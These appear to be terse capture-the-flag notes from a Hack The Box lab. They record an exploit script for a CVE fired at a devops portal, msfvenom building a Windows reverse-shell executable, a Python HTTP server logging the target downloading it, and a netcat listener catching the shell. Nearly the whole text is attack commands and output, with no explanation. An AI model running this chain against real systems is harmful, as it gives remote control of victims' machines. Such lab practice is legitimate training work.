NOTES  

```
python3 CVE-2026-63077.py --cmd "C:\\Windows\\Temp\\rev.exe" http://devops-portal.darkness.htb
```

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.61 LPORT=4444 -f exe -o rev.exe
python3 -m http.server 8000
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: rev.exe
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.170.178 - - [20/Dec/2026 15:02:01] "GET /rev.exe HTTP/1.1" 200 -
10.129.170.178 - - [20/Dec/2026 15:02:01] "GET /rev.exe HTTP/1.1" 200 -
^C
```
```
nc -lvnp 4444
```

<img width="1888" height="742" alt="image" src="https://github.com/user-attachments/assets/4730074a-7198-4511-97b4-0c168387554d" />
<img width="727" height="163" alt="image" src="https://github.com/user-attachments/assets/214ffab9-d1f9-43d4-926c-ef3273bc8636" />


